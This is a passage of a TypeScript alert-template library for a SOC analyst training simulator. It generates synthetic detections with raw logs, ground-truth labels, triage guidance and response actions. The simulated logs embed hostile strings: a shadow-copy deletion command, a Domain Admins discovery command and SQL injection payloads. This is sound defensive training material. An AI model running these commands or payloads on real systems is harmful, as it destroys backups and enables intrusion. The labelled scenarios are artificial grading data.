// ============================================================
// SOC Simulator — alert template library
// 90 realistic detection scenarios across SIEM / EDR / NDR / Firewall /
// WAF / Email GW / IAM / DLP / Cloud / K8s / SCA / Threat-Intel sensors,
// including FP + benign cases, pre-attack recon/resource-development
// templates and multi-stage attack chains (7). Registration checklist for
// NEW templates: ① unique key+title here ② KEY_META in evidence.ts
// ③ LEVEL_FIT in level-fit.ts ④ optionally TRAINING_CATEGORIES in
// training/types.ts ⑤ SOURCE_PRODUCT in shared/siem.ts for new sources.
// Used by the detection engine (mini-services/soc-engine).
// ============================================================

import {
  type EngineAlert, type Severity, type ChainContext, type Rng,
  rr, pick, hex, logTs, isoMinus, rand, pickBag, EXTERNAL_IPS, INTERNAL_IPS, HOSTNAMES, WORKSTATIONS,
  USERNAMES, MALICIOUS_DOMAINS, enrichmentFor, makeAlertId,
} from './ids'
import { buildEvidence, metaForKey } from './evidence'
import { typeIdFor } from '../training/type-map'
import { applyVariant, pickVariant, frequencyOf, frequencyMultiplier } from './variants'
import { BATCH1_TEMPLATES } from './catalogue-v601-b1'
import { TIERED_PATTERN_TEMPLATES } from './patterns-index'
import './catalogue-v601-b1-meta' // registers KEY_META merge, variants, look-alikes, frequencies
import { registerBaseVariantsForAll, registerExpandedVariants } from './catalogue-v601-b1-meta'
import { BATCH2_TEMPLATES } from './catalogue-v601-b2'
import './catalogue-v601-b2-meta'
import { BATCH3_TEMPLATES } from './catalogue-v601-b3'
import './catalogue-v601-b3-meta'
import { BATCH4_TEMPLATES } from './catalogue-v601-b4'
// v215 BATCH 1 (A5): the finance/AppSec+AI/endpoint banks — 66 new
// templates with authored tierBand + estates.
import { BATCH215_FINANCE_TEMPLATES } from './catalogue-v215-finance'
import { BATCH215_APPSEC_TEMPLATES } from './catalogue-v215-appsec-ai'
import { BATCH215_ENDPOINT_TEMPLATES } from './catalogue-v215-endpoint'
// v215: KEY_META + level-fit + email registry for the 66 new templates.
import './catalogue-v215-meta'
// v602: the 2025-2026 internet threat wave — 14 templates authored from the
// researched feed (scripts/threat-pattern-feed.json), every candidate screened
// by the automatic dedup engine before authoring.
import { BATCH602_TEMPLATES } from './catalogue-v602-intelwave'
// v602: KEY_META + level-fit registration for the threat wave.
import './catalogue-v602-meta'
import { BATCH602_CHAINS } from './catalogue-v602-meta'
import './catalogue-v601-b4-meta' // also registers NEW_CHAINS + NEW_BURST_FAMILIES + b4 KEY_META
import { NEW_CHAINS } from './catalogue-v601-b4-meta'
import { productFor, productLabelForEstate, riskScoreFor, entitiesForAlert, huntQueriesFor } from './siem'
import { levelsForKey } from './level-fit'
import { tierBandForKey } from './tier-band'
import { buildPacket } from './packet'
import { titleVariantFor } from './title-variants'
import type { EstateKey } from './estates'

/** v48 R7: version stamp for the template library. Bumped by hand whenever a
 *  template's content changes (payload, evidence, ground truth); attempts and
 *  reports carry it so a historical report always names the exact generation
 *  it was graded against. */
export const TEMPLATE_VERSION = '2026-12-27.1'

export type AlertContent = Omit<EngineAlert, 'id' | 'createdAt'>

export interface AlertTemplate {
  /** v121: public difficulty stamp — the p1/p2/p3 tier ladder;
   *  resolved through difficultyFor at compile time. */
  difficulty?: 'easy' | 'medium' | 'hard'
  key: string
  type: string
  source: string
  severity: Severity
  weight: number
  gen: (ctx?: ChainContext) => AlertContent
  /* v215 BATCH 1 (A2): authored tier-band override. Absent → derived
   * from the level-fit table (L1/L2) or the curated L3_BASIC list. */
  tierBand?: 'L1' | 'L2' | 'L3_BASIC' | 'L3_DEEP'
  /* v215 BATCH 1 (A3): estates this template's story belongs to.
   * Absent → available in every estate (the default for the 609
   * existing templates). Estate-specific stories list their homes. */
  estates?: string[]
}

const ext = (ctx?: ChainContext) => ctx?.extIP ?? pick(EXTERNAL_IPS)
const int = (ctx?: ChainContext) => ctx?.intIP ?? pick(INTERNAL_IPS)
const host = (ctx?: ChainContext) => ctx?.host ?? pick(HOSTNAMES)
const wkst = (ctx?: ChainContext) => ctx?.host ?? pick(WORKSTATIONS)
const user = (ctx?: ChainContext) => ctx?.user ?? pick(USERNAMES)
const dom = (ctx?: ChainContext) => ctx?.domain ?? pick(MALICIOUS_DOMAINS)
const eport = () => rr(40000, 65000)

// ============================================================
// TRUE POSITIVE — ATTACK DETECTIONS
// ============================================================
const ATTACK_TEMPLATES: AlertTemplate[] = [
  {
    key: 'ssh-bruteforce', type: 'Brute Force', source: 'SIEM', severity: 'High', weight: 10,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      const hitCount = rr(35,240)
      return {
      type: 'Brute Force', source: 'SIEM', severity: 'High',
      title: pickBag('ssh-bruteforce', [
      'Multiple failed SSH logins from external IP',
      'SSH brute-force burst from a single external source',
      'Automated SSH credential guessing against a server',
      'Password-guessing flood on the SSH service',
      'Repeated SSH authentication failures — brute-force pattern',
      'External host hammering SSH logins with a wordlist',
    ]),
      description: `${hitCount} failed SSH authentication attempts against ${victimHost} from a single external IP within ${rr(4, 25)} minutes. Attempted usernames include both valid and non-existent accounts, consistent with an automated brute-force tool.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 22, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `${logTs(30)} sshd[${rr(1000, 9999)}]: Failed password for invalid user ${victimUser} from ${extIp} port ${eport()} ssh2\n${logTs(20)} sshd[${rr(1000, 9999)}]: Failed password for ${victimUser} from ${extIp} port ${eport()} ssh2\n... (${hitCount} similar events, threshold=30/10m)`,
      mitreId: 'T1110.001', mitreName: 'Brute Force: Password Guessing', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Is the source IP external? Do the attempted usernames match real accounts? Were there any SUCCESSFUL logins from this IP afterwards? Check threat intel for the source IP.',
      why: 'High-volume failed authentications from an external IP against valid account names is automated credential guessing. Even without a successful login it must be blocked and monitored — the same IP frequently returns with refined wordlists.',
      actions: ['Block source IP at perimeter firewall', 'Search auth logs for any SUCCESS from this IP', 'Verify MFA is enforced on targeted accounts', 'Add source IP to SIEM watchlist for 30 days'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'password-spray', type: 'Password Spraying', source: 'IAM', severity: 'High', weight: 7,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const hitCount = rr(40,180)
      const count = rr(15,60)
      return {
      type: 'Password Spraying', source: 'IAM', severity: 'High',
      title: pickBag('password-spray', [
      'One password tried against many accounts (password spray)',
      'Password spray detected across the identity provider',
      'Low-and-slow credential spray against many accounts',
      'Same password rotating across multiple usernames',
      'Identity provider flags coordinated password spraying',
      'Spray pattern: single password, many distinct accounts',
    ]),
      description: `Identity provider flagged ${hitCount} authentication attempts using the SAME password across ${count} different accounts from one source. Each account received only 1-2 attempts — a classic password-spray pattern designed to evade lockout thresholds.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'dc-01', username: `${count} accounts`,
      rawLog: `{"ts":"${logTs(10)}","event":"auth_failed","src":"${extIp}","tenant":"corp","attempts":${hitCount},"distinct_users":${count},"per_user_attempts":1,"password_hash_match":"same_across_attempts","policy":"spray_detection"}`,
      mitreId: 'T1110.003', mitreName: 'Brute Force: Password Spraying', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Password spraying = many accounts, FEW attempts each (opposite of brute force). Check if ANY of the accounts authenticated successfully. Identify which accounts exist vs. not.',
      why: 'The same credential tested against dozens of distinct accounts with per-account attempt counts below lockout thresholds is a password spray. This is one of the most common initial-access techniques against cloud identities.',
      actions: ['Force password reset on all targeted accounts', 'Check for successful auth from the source IP', 'Block source IP at WAF / identity provider', 'Review sign-in risk policies and MFA coverage'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'phishing-attachment', type: 'Phishing', source: 'Email Gateway', severity: 'High', weight: 9,
    gen: (ctx) => {
      const recipientCount = rr(3, 18) // single source of truth: description + raw log must agree
      const attackerDomain = dom(ctx)
      return {
      type: 'Phishing', source: 'Email Gateway', severity: 'High',
      title: pickBag('phishing-attachment', [
      'Phishing email with macro attachment delivered to users',
      `Sandbox-detonated macro phish delivered to ${recipientCount} inboxes`,
      `Macro attachment (PasswordReset.docm) phish reached ${recipientCount} mailboxes`,
      'IT-helpdesk impersonation phish with weaponized attachment',
      'Email gateway catches macro-laden phishing after delivery',
      `Weaponized document phish — ${recipientCount} recipients before purge`,
    ]),
      description: `Email gateway sandbox detonated a macro-enabled attachment impersonating the IT helpdesk. The document downloads a second-stage payload from an external host. Delivered to ${recipientCount} recipients before detection — the full mailbox purge list is in the Email evidence tab.`,
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: user(ctx),
      rawLog: `ts=${logTs(8)} from="IT-Helpdesk <it-helpdesk@${attackerDomain}>" recipients=${recipientCount} subject="Urgent: Password reset required within 24h" attachment="PasswordReset.docm" sha256=${hex(64)} sandbox_verdict="macro_downloads_payload" c2_url="hxxp://${attackerDomain}/gate.php" delivery_status="delivered"`,
      mitreId: 'T1566.001', mitreName: 'Phishing: Spearphishing Attachment', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'This is a confirmed malicious email (sandbox verdict). Speed matters: find out whether any recipient OPENED the attachment, then hunt the payload on endpoints. Purge remaining copies from mailboxes.',
      why: 'The sandbox detonation is definitive — the macro fetches a remote payload. A phishing email that reached user inboxes is a live initial-access attempt; every minute increases the chance a user opens it.',
      actions: ['Purge all copies from every mailbox (gateway search & destroy)', 'Identify recipients and check endpoint telemetry for the attachment hash', 'Block sender domain + payload URL at gateway/proxy', 'Reset credentials for any user who opened the attachment'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'phishing-url-click', type: 'Phishing', source: 'Web Proxy', severity: 'Medium', weight: 7,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const attackerDomain = dom(ctx)
      return {
      type: 'Phishing', source: 'Web Proxy', severity: 'Medium',
      title: pickBag('phishing-url-click', [
      'User clicked credential-phishing link',
      'Credentials submitted to a look-alike login page',
      'Proxy flags form POST to known phishing domain',
      'Employee entered credentials on a fake Microsoft login',
      'Freshly-registered domain serving credential-theft page',
      'Phishing link click with credential submission (proxy telemetry)',
    ]),
      description: `Web proxy logs show ${victimUser} on ${victimHost} navigated to a look-alike Microsoft login page at ${attackerDomain} and submitted the form. The domain was registered ${rr(3, 30)} days ago and is flagged by two intel feeds.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: victimUser,
      rawLog: `${logTs(6)} PROXY user=${victimUser} host=${victimHost} method=POST url="https://${attackerDomain}/login" url_category="newly_seen_login" submitted_fields=["email","password"] bytes_in=${rr(400, 900)} bytes_out=${rr(1200, 2600)} action=allowed`,
      mitreId: 'T1566.002', mitreName: 'Phishing: Spearphishing Link', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'A form POST to a phishing domain means credentials were very likely harvested. Treat the account as compromised until proven otherwise: reset password, revoke sessions/tokens, review recent activity of that account.',
      why: 'The user did not merely receive a phish — proxy telemetry shows they submitted credentials to a known look-alike domain. Assume the credentials are now in attacker hands; the account needs immediate containment.',
      actions: ['Force password reset + revoke all active sessions for the user', 'Review sign-in logs for the account (new locations/IMAP)', 'Block the domain at proxy and DNS resolver', 'Check whether the user downloaded any files from the domain'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'malware-dropper', type: 'Malware', source: 'EDR', severity: 'Critical', weight: 8,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Malware', source: 'EDR', severity: 'Critical',
      title: pickBag('malware-dropper', [
      'Trojan dropper executed on endpoint',
      'Office document spawned dropper from a Temp path',
      'EDR halts trojan showing injection + persistence behaviors',
      'Word-parented payload executing on a workstation',
      'Emotet-class dropper detected mid-execution',
      'Malware beacon + Run-key persistence on endpoint',
    ]),
      description: `EDR behavioral engine detected a suspicious binary executing from a user-writable path on ${victimHost}. The process injected into explorer.exe, established an outbound connection, and attempted to persist via a Run registry key.`,
      srcIP: int(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(4)}","host":"${victimHost}","proc":"update.exe","pid":${rr(1000, 9999)},"parent":"winword.exe","path":"C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Local\\\\Temp\\\\","sha256":"${ctx?.dropperSha ?? hex(64)}","detection":"Trojan.Emotet.Dropper","behaviors":["process_injection:explorer.exe","run_key_persist","https_beacon:${extIp}"],"action":"detected"}`,
      mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Parent process is an Office app — this is a document-triggered execution. Isolate the host NOW, preserve evidence, then hunt for lateral movement. Do NOT just delete the file.',
      why: 'Office parent process + execution from Temp + injection + persistence + outbound beacon is a textbook dropper. This endpoint must be treated as fully compromised and isolated for forensics.',
      actions: ['Network-isolate the endpoint via EDR (do not power off)', 'Capture memory + triage package for forensics', 'Block C2 IP and file hash across the estate', 'Hunt the hash on all endpoints', 'Reset credentials of the logged-on user'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'c2-beacon', type: 'C2 Communication', source: 'NDR', severity: 'Critical', weight: 8,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      return {
      type: 'C2 Communication', source: 'NDR', severity: 'Critical',
      title: pickBag('c2-beacon', [
      'Periodic C2 beaconing consistent with Cobalt Strike',
      'Regular-interval outbound beaconing (Cobalt Strike profile)',
      'JA3 fingerprint matches known C2 framework',
      'Malleable C2 traffic from workstation to external host',
      'Endpoint beaconing to C2 on a fixed 60s cadence',
      'NDR flags repeating check-in traffic to attacker infrastructure',
    ]),
      description: `Network detection analytics found ${victimHost} contacting ${extIp} every 60s (±20% jitter) for the last ${ctx?.stageEventTs ? Math.max(2, Math.round((Date.now() - Date.parse(ctx.stageEventTs)) / 60000)) : rr(30, 180)} minutes. TLS fingerprint (JA3) and URI structure match known Cobalt Strike Malleable C2 profiles.`,
      srcIP: intIp, dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: user(ctx),
      rawLog: `{"ts":"${logTs(1)}","src":"${intIp}","dst":"${extIp}:443","proto":"tcp","interval_s":60,"jitter":0.2,"bytes_out":${rr(28000, 38000)},"bytes_in":${rr(300, 800)},"ja3":"72a589da0cb4c6c08c6b","uri":"/api/v1/health","ssl_cn":"${dom(ctx)}","verdict":"cobalt_strike_malleable_c2","conf":${rr(90, 99)}}`,
      mitreId: 'T1071.001', mitreName: 'Application Layer Protocol: Web Protocols', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Regular interval + jitter + small request/large response asymmetry = beacon. Check how long it has been going (dwell time), then isolate the host and preserve the PCAP before blocking (so you keep evidence).',
      why: 'Machine-timed callbacks with jitter, consistent payload sizes and a JA3 matching known C2 tooling mean an implant is running on this host. The host is compromised — this becomes an incident.',
      actions: ['Isolate the host immediately (EDR containment)', 'Capture PCAP of the C2 session BEFORE blocking the IP', 'Block C2 domain/IP at firewall, proxy and DNS', 'Open a Severity-1 incident and check for lateral movement', 'Hunt the JA3 hash across the network'],
      enrichment: enrichmentFor('c2'),
      }
    },
  },
  {
    key: 'dns-tunneling', type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium', weight: 6,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      const attackerDomain = dom(ctx)
      const hitCount = rr(60,300)
      return {
      type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium',
      title: 'DNS tunneling / exfil channel suspected',
      description: `Recursive resolver analytics flagged ${hitCount} TXT queries from ${victimHost} toward ${attackerDomain} with high-entropy subdomains up to 63 chars. Response sizes are near the 255-byte TXT limit — consistent with DNS tunneling used for C2 or data theft.`,
      srcIP: intIp, dstIP: '10.0.1.1', srcPort: eport(), dstPort: 53, protocol: 'UDP',
      hostname: victimHost, username: user(ctx),
      rawLog: `${logTs(3)} dns_query src=${intIp} qname="${hex(18)}.${hex(8)}.${attackerDomain}" qtype=TXT resp_len=${rr(220, 255)} entropy=4.7 qpm=${hitCount} unique_subdomains=${rr(200, 900)} action="logged"`,
      mitreId: 'T1071.004', mitreName: 'Application Layer Protocol: DNS', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Long high-entropy subdomains + TXT records + high query rate is encoded data inside DNS. Identify the process making the queries and whether confidential data could be encoded in them.',
      why: 'Legitimate software does not generate hundreds of random 63-character TXT subdomains. This is a covert DNS channel — commonly used to bypass egress filtering because DNS is almost always allowed out.',
      actions: ['Sinkhole the domain at the resolver', 'Identify the process on the host issuing queries', 'Estimate exfiltrated volume (query count × payload size)', 'Full AV/EDR scan of the host', 'Consider restricting TXT lookups for external domains'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'ransomware', type: 'Ransomware', source: 'EDR', severity: 'Critical', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const eventCount = rr(500,8000)
      return {
      type: 'Ransomware', source: 'EDR', severity: 'Critical',
      title: 'Mass File Encryption Activity Detected',
      description: `EDR detected mass file modification on ${victimHost}: ${eventCount} files renamed with .locked extension in ${rr(60, 400)} seconds, shadow copies deleted (vssadmin), and a ransom note (READ_ME.txt) dropped in multiple shares. Encryption is still in progress.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: null, dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: user(ctx),
      rawLog: `{"ts":"${logTs(0)}","host":"${victimHost}","event":"mass_file_encryption","files_affected":${eventCount},"new_extension":".locked","note":"READ_ME.txt","vss_delete":"vssadmin delete shadows /all /quiet","proc":"vssadmin.exe→${hex(8)}.exe","shares_touched":["\\\\file-server-01\\\\public","\\\\file-server-01\\\\finance"],"crypto_wallet":"bc1q${hex(20)}","status":"IN_PROGRESS"}`,
      mitreId: 'T1486', mitreName: 'Data Encrypted for Impact', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'SEV-1. Isolate the host but DO NOT power off (memory forensics). Kill the encryption process via EDR. Protect backups IMMEDIATELY — ransomware hunts for them next. Notify IR lead + management.',
      why: 'Mass renaming + shadow-copy deletion + ransom notes + SMB share encryption is active ransomware, not a detection anomaly. Minutes matter: every minute of continued execution encrypts more data.',
      actions: ['SEV-1: activate incident response + management notification', 'Isolate host(s) via EDR — do NOT power off', 'Kill the encryption process tree via EDR remote action', 'Take backup systems offline / verify backup integrity', 'Identify patient zero and the initial access vector', 'Preserve ransom note + samples for negotiator/forensics'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'lateral-wmi', type: 'Lateral Movement', source: 'SIEM', severity: 'High', weight: 6,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Lateral Movement', source: 'SIEM', severity: 'High',
      title: 'Suspicious remote WMI execution to server',
      description: `WMI event-subscription execution detected from ${wkst(ctx)} targeting ${victimHost} — a workstation initiating management traffic to a production server. The source host has no change ticket and does not belong to any admin jump-host group.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 135, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `${logTs(5)} WMI src=${srcIntIp} dst=${dstIntIp}:135 user=${victimUser} method="Win32_Process.Create" cmdline="cmd.exe /c whoami && net group \\"Domain Admins\\" /domain" lateral=true src_asset_class=workstation dst_asset_class=server ticket=none`,
      mitreId: 'T1047', mitreName: 'Windows Management Instrumentation', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Workstation→server WMI with discovery commands (whoami, net group) is attacker reconnaissance. Check whether the SOURCE workstation is compromised — this alert is usually the second act, not the first.',
      why: 'The command line performs privilege discovery (net group Domain Admins) over covert remote execution from a non-admin asset with no change ticket. This is an intruder enumerating the domain from a foothold.',
      actions: ['Investigate and isolate the SOURCE workstation', 'Review all WMI/WinRM activity from that source', 'Check destination host for new accounts/scheduled tasks', 'Search authentication logs for the involved account', 'Escalate — lateral movement means the perimeter was already breached'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'lateral-psexec', type: 'Lateral Movement', source: 'EDR', severity: 'High', weight: 5,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Lateral Movement', source: 'EDR', severity: 'High',
      title: 'PsExec-style remote service installation',
      description: `A remote service named PSEXESVC was installed on ${victimHost} by ${victimUser} from ${srcIntIp}, followed by execution of an unsigned binary from an ADMIN$ share drop.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(3)}","host":"${victimHost}","event":"service_install","service":"PSEXESVC","installed_by":"${victimUser}","remote_src":"${srcIntIp}","image":"\\\\\\\\${srcIntIp}\\\\ADMIN$\\\\${hex(6)}.exe","signed":false,"cmdline":"${hex(6)}.exe -i","logon_type":3}`,
      mitreId: 'T1021.002', mitreName: 'Remote Services: SMB/Windows Admin Shares', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'Admin-share binary drop + remote service creation is PsExec-style tooling (used by admins AND attackers). Distinguish by context: asset classes, ticket, timing, and what the dropped binary does next.',
      why: 'An unsigned executable dropped via ADMIN$ and launched as a service from a non-jump-host machine, with no change record, matches attacker lateral movement tooling far more than standard admin practice.',
      actions: ['Quarantine the dropped binary (hash it first)', 'Pull the source host into investigation', 'Check scheduled tasks / services / run keys on destination', 'Map the full SMB session history between the two hosts', 'Escalate to Tier 2 with both hostnames'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'impossible-travel', type: 'Account Compromise', source: 'IAM', severity: 'Critical', weight: 7,
    gen: (ctx) => {
      // data quality: ONE source of truth for geo + gap so description, raw log and enrichment agree
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      const gapMin = 10 // prior sign-in is logTs(600) → exactly 10 minutes
      const extIp = ext(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Account Compromise', source: 'IAM', severity: 'Critical',
      title: pickBag('impossible-travel', [
      'Impossible travel — privileged account used from two countries',
      `Privileged sign-in from ${geo} minutes after the HQ session`,
      'Two simultaneous sessions from distant geographies',
      'Account used from two countries within minutes',
      'Foreign sign-in with no travel history (impossible travel)',
      'Concurrent HQ + overseas sessions on a privileged account',
    ]),
      description: `Privileged account ${victimUser} authenticated successfully from ${geo} ${gapMin} minutes after a successful sign-in from the corporate office (Ashburn, US). Both sessions are currently ACTIVE. The new location has no prior history for this account.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: victimUser,
      rawLog: `{"ts":"${logTs(2)}","event":"sign_in_success","user":"${victimUser}","src":"${extIp}","geo":"${geo}","device":"unknown","mfa":"satisfied_by_claim","risk":"high","prior_sign_in":{"ts":"${logTs(600)}","geo":"Ashburn US (HQ)","device":"corp-laptop"},"sessions_active":2,"impossible_travel":true,"travel_minutes":${gapMin}}`,
      mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Stealth',
      groundTruth: 'True Positive',
      triageGuide: 'Two active sessions from mutually distant geographies is physically impossible — one is the attacker. Treat the account as compromised: revoke sessions FIRST, then reset, then review what the foreign session did.',
      why: 'The MFA "satisfied_by_claim" flag plus an unseen device in a new country means the attacker likely used a stolen session token (AiTM phishing), bypassing the password AND the second factor. Only full session revocation cuts them off.',
      actions: ['Revoke ALL sessions/tokens for the account immediately', 'Force password reset + re-register MFA', 'Audit mailbox rules & OAuth grants created by the foreign session', 'Identify the AiTM phishing entry point', 'Check for other accounts with the same pattern'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }), // enrichment geo = event geo (no contradiction)
      }
    },
  },
  {
    key: 'kerberoasting', type: 'Credential Access', source: 'SIEM', severity: 'High', weight: 5,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimUser = user(ctx)
      const count = rr(12,60)
      const tinyCount = rr(1,4)
      return {
      type: 'Credential Access', source: 'SIEM', severity: 'High',
      title: 'Bulk Kerberos Service Ticket (TGS) Requests',
      description: `Account ${victimUser} requested TGS tickets for ${count} SPNs within ${tinyCount} minutes, including high-value SQL and backup service accounts. RC4 (weak) encryption was requested for all tickets — offline cracking preparation.`,
      srcIP: intIp, dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'TCP',
      hostname: 'dc-01', username: victimUser,
      rawLog: `${logTs(4)} KERBEROS src=${intIp} user=${victimUser} etype=RC4-HMAC spn_count=${count} window="${tinyCount}m" notable_spns=["MSSQLSvc/sql-prod-01","MSSQLSvc/sql-prod-02","backup/srv-backup"] request_rate=abnormal event=4769`,
      mitreId: 'T1558.003', mitreName: 'Steal or Forge Kerberos Tickets: Kerberoasting', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'Any user can request service tickets — the abuse signal is BULK requests with RC4 from a non-service host. Find the tool on the source host, then check whether the targeted service accounts have long, crackable passwords.',
      why: 'Requesting many RC4-encrypted service tickets from a workstation (where Rubeus/Impacket run) indicates offline password cracking prep. Compromised service accounts often have 90+ day passwords that crack in hours.',
      actions: ['Investigate the source host for Rubeus/Impacket artifacts', 'Rotate passwords of targeted service accounts (25+ chars)', 'Audit the involved account\'s group memberships', 'Consider AES-only Kerberos policy', 'Check domain logs for subsequent ticket usage'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'data-exfil', type: 'Data Exfiltration', source: 'DLP', severity: 'Critical', weight: 6,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      const attackerDomain = dom(ctx)
      const count = rr(20,90)
      return {
      type: 'Data Exfiltration', source: 'DLP', severity: 'Critical',
      title: 'Bulk sensitive data transfer to external storage',
      description: `DLP detected ${rr(2, 12)} GB leaving ${victimHost} toward ${attackerDomain} (external cloud storage). Files match the "Customer PII" and "Financial" classifiers. Transfer occurred outside business hours and is ${count}x the host's 30-day baseline.`,
      srcIP: int(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(15)}","src_host":"${victimHost}","user":"${victimUser}","dst":"${attackerDomain} [${extIp}]","bytes":${rr(2000000000, 12000000000)},"files":${rr(80, 700)},"dlp_classifiers":["Customer_PII","PCI_Financial"],"baseline_multiple":${count},"after_hours":true,"protocol":"HTTPS"}`,
      mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
      groundTruth: 'True Positive',
      triageGuide: 'Confirm with the data owner whether an authorized transfer exists (no ticket = escalate). Then: who/what process moved the files, exactly which classifiers, and has the destination been seen before? Legal/DPO may need notification.',
      why: 'Classified PII leaving to personal cloud storage after hours at 20-90x baseline has no legitimate explanation without a change/transfer ticket. This is either data theft or a severely misconfigured sync — both are reportable events.',
      actions: ['Block the destination domain/IP', 'Identify the process or sync client responsible', 'Inventory exactly which records left (breach assessment)', 'Notify DPO/legal for regulatory assessment (GDPR 72h clock)', 'Preserve logs + endpoint evidence', 'Open a SEV-1/SEV-2 incident'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'sqli', type: 'Web Attack', source: 'WAF', severity: 'High', weight: 6,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const victimHost = host(ctx)
      return {
      type: 'Web Attack', source: 'WAF', severity: 'High',
      title: 'SQL injection attempts against customer portal',
      description: `WAF blocked ${rr(30, 400)} requests containing SQL injection payloads targeting /api/login and /api/search on ${victimHost}. Payloads progress from simple OR-1=1 tautologies to time-based blind injection — an active, learning attacker.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: 'anonymous',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=${extIp} req="POST /api/login" body="email=admin'--&pass=x" rule=942100 sqli_score=${rr(40, 95)} | ts=${logTs(1)} waf=BLOCK src=${extIp} req="GET /api/search?q=1%27%20AND%20SLEEP(5)--%20" rule=942130`,
      mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'WAF blocked the requests — but check for BYPASSES: any 2xx responses to similar payloads (encoding tricks)? Correlate app-layer logs for slow queries (blind SQLi timing). Assume the attacker will keep probing.',
      why: 'Escalating payload sophistication shows a human-directed attack, not a scanner. Even when blocked, this proves someone is actively hunting an injection path into the application — worth tracking and hardening.',
      actions: ['Verify no WAF bypasses produced 2xx responses', 'Check DB slow-query logs for SLEEP/BENCHMARK artifacts', 'Add source IP to blocklist + rate-limit the endpoints', 'Notify AppSec for parameterized-query review', 'Create a watchlist for the source IP'],
      enrichment: enrichmentFor('scanner'),
      }
    },
  },
  {
